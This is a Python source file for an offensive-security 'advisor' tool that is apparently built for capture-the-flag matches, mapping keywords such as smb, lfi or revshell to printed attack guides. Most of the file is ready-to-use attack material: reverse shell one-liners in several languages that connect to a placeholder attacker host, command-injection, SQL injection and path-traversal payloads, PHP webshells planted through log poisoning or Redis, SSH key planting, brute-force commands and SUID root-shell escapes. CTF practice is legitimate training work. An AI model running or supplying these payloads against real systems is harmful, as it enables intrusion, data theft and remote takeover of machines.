"""
advisor.py — the "ask the tool" advisor. A deterministic knowledge base that
teaches you what to do. This REPLACES the (banned) AI: you type a topic, it
prints a full methodology — no model, no guessing, always the same good answer.

Usage:
    python3 run.py advise <keyword>
    e.g.  advise smb | advise 445 | advise lfi | advise vsftpd | advise methodology
"""
from __future__ import annotations

from . import ui
from .playbook import BANNER_CVES

# keyword/alias -> canonical topic
ALIASES = {
    "21": "ftp", "ftp": "ftp",
    "22": "ssh", "ssh": "ssh",
    "139": "smb", "445": "smb", "smb": "smb", "samba": "smb", "netbios": "smb",
    "80": "web", "443": "web", "8080": "web", "web": "web", "http": "web",
    "lfi": "lfi", "path_trav": "lfi", "inclusion": "lfi", "traversal": "lfi",
    "sqli": "sqli", "sql": "sqli", "injection": "sqli",
    "rce": "cmd", "cmd": "cmd", "command": "cmd", "cmd_inject": "cmd",
    "161": "snmp", "snmp": "snmp",
    "2049": "nfs", "111": "nfs", "nfs": "nfs",
    "6379": "redis", "redis": "redis",
    "3306": "mysql", "mysql": "mysql",
    "privesc": "privesc", "priv": "privesc", "root": "privesc",
    "gtfobins": "gtfobins", "gtfo": "gtfobins", "suid": "gtfobins", "sudo": "gtfobins",
    "shell": "revshell", "revshell": "revshell", "reverse": "revshell",
    "upgrade": "shellupgrade", "tty": "shellupgrade", "stabilise": "shellupgrade",
    "method": "methodology", "methodology": "methodology", "start": "methodology",
}

GUIDES = {
    "methodology": """\
GENERAL METHODOLOGY (any target)
1. Recon:   reconx <ip> --steps --loot
2. Enumerate EVERY open port fully before exploiting — the way in is often the
   quietest service, not the obvious one.
3. Foothold: get a shell or file read via the weakest service.
4. Stabilise: upgrade to a proper shell (python3 -c 'import pty;pty.spawn("/bin/bash")').
5. Loot user flag (usually /home/<user>/user.txt).
6. Privesc: see `advise privesc`. Loot root flag (/root/root.txt).
Tip: keep notes per port. The password/username you find on one service often
unlocks another (FTP creds -> SSH, SMB creds -> login).""",

    "ftp": """\
FTP (21)
1. Anonymous:  ftp <ip>   (user: anonymous, pass: anything)  — reconx --loot does this.
2. Version:    nmap -p21 -sV --script ftp-anon,ftp-vsftpd-backdoor,ftp-proftpd-backdoor <ip>
   - vsftpd 2.3.4 -> backdoor (CVE-2011-2523)
   - ProFTPd 1.3.5 -> mod_copy (SITE CPFR/CPTO) -> write a webshell
3. Download all:   wget -r ftp://anonymous:anon@<ip>/
4. Brute (last):   hydra -L users.txt -P rockyou.txt ftp://<ip>
5. Loot: read files for creds/usernames -> reuse on SSH/SMB.""",

    "ssh": """\
SSH (22)
1. Version:  nmap -p22 -sV <ip>   (OpenSSH <7.7 -> username enumeration CVE-2018-15473)
2. Try creds you found elsewhere FIRST:  ssh user@<ip>
3. Private key found? chmod 600 key; ssh -i key user@<ip>
   - key passphrase: ssh2john key > hash; john --wordlist=rockyou.txt hash
4. Brute (slow, last resort): hydra -l <user> -P rockyou.txt ssh://<ip>
5. Note: SSH is rarely the way IN — it's where you USE creds found elsewhere.""",

    "smb": """\
SMB (139/445)
1. Enum:    enum4linux-ng -A <ip>     (users, shares, OS, domain)
2. Shares:  smbclient -N -L //<ip>    (null session)
            smbmap -H <ip>            (read/write permissions)
3. Browse:  smbclient -N //<ip>/<share>    then: recurse ON; prompt OFF; mget *
4. Vulns:   nmap -p445 --script smb-vuln-* <ip>
   - MS17-010 (EternalBlue), Samba usermap_script (CVE-2007-2447), SambaCry (CVE-2017-7494)
5. With creds: smbclient //<ip>/<share> -U <user>%<pass>
6. Loot: configs, backups, .txt files -> creds. reconx --loot pulls text files for you.""",

    "web": """\
WEB (80/443/8080)
1. Fingerprint:  whatweb http://<ip>   + browse the site + view-source.
2. Dirs/files:   gobuster dir -u http://<ip> -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak
                 feroxbuster -u http://<ip> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt
3. Quick wins:   /robots.txt, /.git/ (git-dumper), /backup, default creds, admin panels.
4. CMS:  WordPress -> wpscan --url http://<ip> --enumerate u,vp
         (Joomla -> joomscan, Drupal -> droopescan)
5. Params (?id=, ?file=, ?page=): test for sqli / lfi / cmd — see those advise topics.
6. nmap --script http-enum,http-shellshock,http-git -p80 <ip>""",

    "lfi": """\
LFI / PATH TRAVERSAL  (?page= ?file= ?include=)
1. Confirm:  ?page=../../../../etc/passwd   (reconx detects this)
2. Depth/bypass if filtered:
   - ....//....//etc/passwd        (strip-once bypass)
   - ..%2f..%2fetc%2fpasswd        (URL-encode)
   - php://filter/convert.base64-encode/resource=index.php   (read source)
3. Read flags:  ?page=../../../../home/<user>/user.txt   (user from /etc/passwd)
   reconx --loot tries common flag paths automatically.
4. LFI -> RCE (log poisoning):
   - poison User-Agent with <?php system($_GET['c']); ?> then
     ?page=/var/log/apache2/access.log&c=id
   - or ?page=php://input  with PHP in the POST body.""",

    "sqli": """\
SQL INJECTION  (?id= login forms)
1. Detect:   add '  -> SQL error = vulnerable (error-based). reconx detects this.
2. Login bypass:  ' OR 1=1-- -
3. Columns:  ?id=1 ORDER BY 3-- -   (increase until error)
4. UNION dump:
   ?id=0 UNION SELECT 1,2,3-- -                     (find reflected column)
   ?id=0 UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
   ?id=0 UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
   ?id=0 UNION SELECT 1,concat(user,0x3a,pass),3 FROM users-- -
5. Automate:  sqlmap -u 'http://<ip>/page?id=1' --batch --dbs  then --dump
6. Blind: use --technique=B or time-based (sleep).""",

    "cmd": """\
COMMAND INJECTION  (?host= ?ip= ?cmd=)
1. Detect:  127.0.0.1;id   |  127.0.0.1|id  |  127.0.0.1`id`  |  $(id)
   reconx detects 'uid=' in the response.
2. Read flag:  127.0.0.1;cat /home/*/user.txt
3. Reverse shell:
   127.0.0.1;bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'
   (listener:  nc -lvnp 4444)
4. If filtered: try ${IFS} for spaces, newline %0a, backticks, base64:
   echo <b64>|base64 -d|bash""",

    "snmp": """\
SNMP (161/udp)
1. snmpwalk -v2c -c public <ip>              (default community 'public')
2. onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <ip>
3. snmp-check <ip>   (clean dump: users, processes, software, network)
4. Look for: usernames, running processes with passwords in args, installed software.""",

    "nfs": """\
NFS (111/2049)
1. showmount -e <ip>                 (list exported shares)
2. mkdir /tmp/nfs; mount -o nolock -t nfs <ip>:/<share> /tmp/nfs
3. Read files. If root_squash is off, you can plant an SUID binary as 'root'.
4. Look for ssh keys, configs, flags in the mounted share.""",

    "redis": """\
REDIS (6379)  — unauthenticated
1. redis-cli -h <ip>    then:  INFO ; CONFIG GET dir ; keys *
2. Webshell: CONFIG SET dir /var/www/html; CONFIG SET dbfilename shell.php;
   SET x "<?php system($_GET['c']);?>"; SAVE
3. SSH key: write your pubkey into /root/.ssh/authorized_keys the same way.""",

    "mysql": """\
MYSQL (3306)
1. mysql -h <ip> -u root            (blank/weak password)
2. nmap -p3306 --script mysql-empty-password,mysql-users,mysql-databases <ip>
3. With access: show databases; use <db>; select * from users;  (dump creds -> reuse)""",

    "gtfobins": """\
GTFOBins — abuse a SUID binary or a sudo-allowed binary for root
(keep an offline copy of gtfobins.github.io before the match)
Common ones (run the SUID binary, or 'sudo <bin>'):
  find . -exec /bin/sh -p \\; -quit        # find (SUID) -> root shell
  vim -c ':!/bin/sh'                       # vim / less / more / man
  awk 'BEGIN{system("/bin/sh")}'
  python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
  nmap --interactive  then  !sh            # old nmap
  env /bin/sh -p ; bash -p                 # bash SUID
  cp /bin/bash /tmp/b; chmod +s /tmp/b     # if you can write SUID
Check first:  sudo -l   and   find / -perm -4000 2>/dev/null""",

    "revshell": """\
REVERSE SHELLS  (listener: nc -lvnp 4444 on YOUR box)
bash:  bash -c 'bash -i >& /dev/tcp/<YOU>/4444 0>&1'
sh:    sh -i >& /dev/tcp/<YOU>/4444 0>&1
nc:    nc <YOU> 4444 -e /bin/bash      (or mkfifo variant if -e missing)
python: python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("<YOU>",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
php:   php -r '$s=fsockopen("<YOU>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
URL-encode it for web RCE. revshells.com has every variant (keep offline).""",

    "shellupgrade": """\
UPGRADE A DUMB SHELL TO A REAL TTY
1. python3 -c 'import pty;pty.spawn("/bin/bash")'
2. Ctrl+Z   (background it)
3. stty raw -echo; fg        (on your box)   then press Enter twice
4. export TERM=xterm         (for clear/less/vim)
Now you have arrows, tab-complete, and Ctrl+C won't kill your shell.""",

    "privesc": """\
LINUX PRIVESC (after a shell)
1. Auto-enum:  run linpeas.sh  (keep a local copy — no internet in the match)
2. Quick checks:
   sudo -l                      (misconfigured sudo -> GTFOBins)
   find / -perm -4000 2>/dev/null   (SUID binaries -> GTFOBins)
   cat /etc/crontab ; ls -la /etc/cron.*   (writable cron scripts)
   getcap -r / 2>/dev/null       (capabilities)
   ls -la /home/*; cat ~/.bash_history
3. Kernel: uname -a -> search local exploit DB (keep searchsploit offline).
4. GTFOBins is your friend for any SUID/sudo binary — keep an offline copy.""",
}


def lookup(keyword: str) -> str:
    k = keyword.lower().strip()
    topic = ALIASES.get(k)
    # CVE/software match from the banner table
    cve_hits = [note for sub, note in BANNER_CVES if k in sub or sub.split()[0] in k]
    out = []
    if topic and topic in GUIDES:
        out.append(GUIDES[topic])
    elif not cve_hits:
        # try substring against guide names
        for name, text in GUIDES.items():
            if k in name:
                out.append(text)
                break
    if cve_hits:
        out.append("KNOWN CVEs matching '%s':\n  - %s" % (keyword, "\n  - ".join(cve_hits)))
    if not out:
        out.append("No guide for '%s'. Topics: %s"
                   % (keyword, ", ".join(sorted(set(GUIDES)))))
    return "\n\n".join(out)


import re as _re
_CVE_RE = _re.compile(r"(CVE-\d{4}-\d{3,7})", _re.I)


def _colorize(text: str) -> str:
    """Title (cyan), numbered step markers (yellow), CVE tokens (red).
    A blank line is inserted before each numbered step for readability."""
    out = []
    for i, line in enumerate(text.splitlines()):
        # CVE tokens -> red, anywhere on the line
        line = _CVE_RE.sub(lambda m: ui.red(m.group(1)), line)
        is_step = bool(line[:2].strip().rstrip(".").isdigit())
        # breathing room before a new step / the CVE section
        if (is_step or line.startswith("KNOWN CVEs")) and out and out[-1] != "":
            out.append("")
        if i == 0 or line.startswith("KNOWN CVEs"):
            out.append(ui.cyan(line))
        elif is_step:
            n, _, rest = line.partition(".")
            out.append(ui.yellow(n + ".") + rest)
        else:
            out.append(line)
    return "\n".join(out)


def colored(keyword: str) -> str:
    """Colorized advisor output — use this anywhere we print to a terminal."""
    return _colorize(lookup(keyword))


def run(args):
    if not args:
        print("usage: python3 run.py advise <keyword>")
        print("topics:", ui.cyan(", ".join(sorted(set(GUIDES)))))
        return
    print(colored(" ".join(args)))
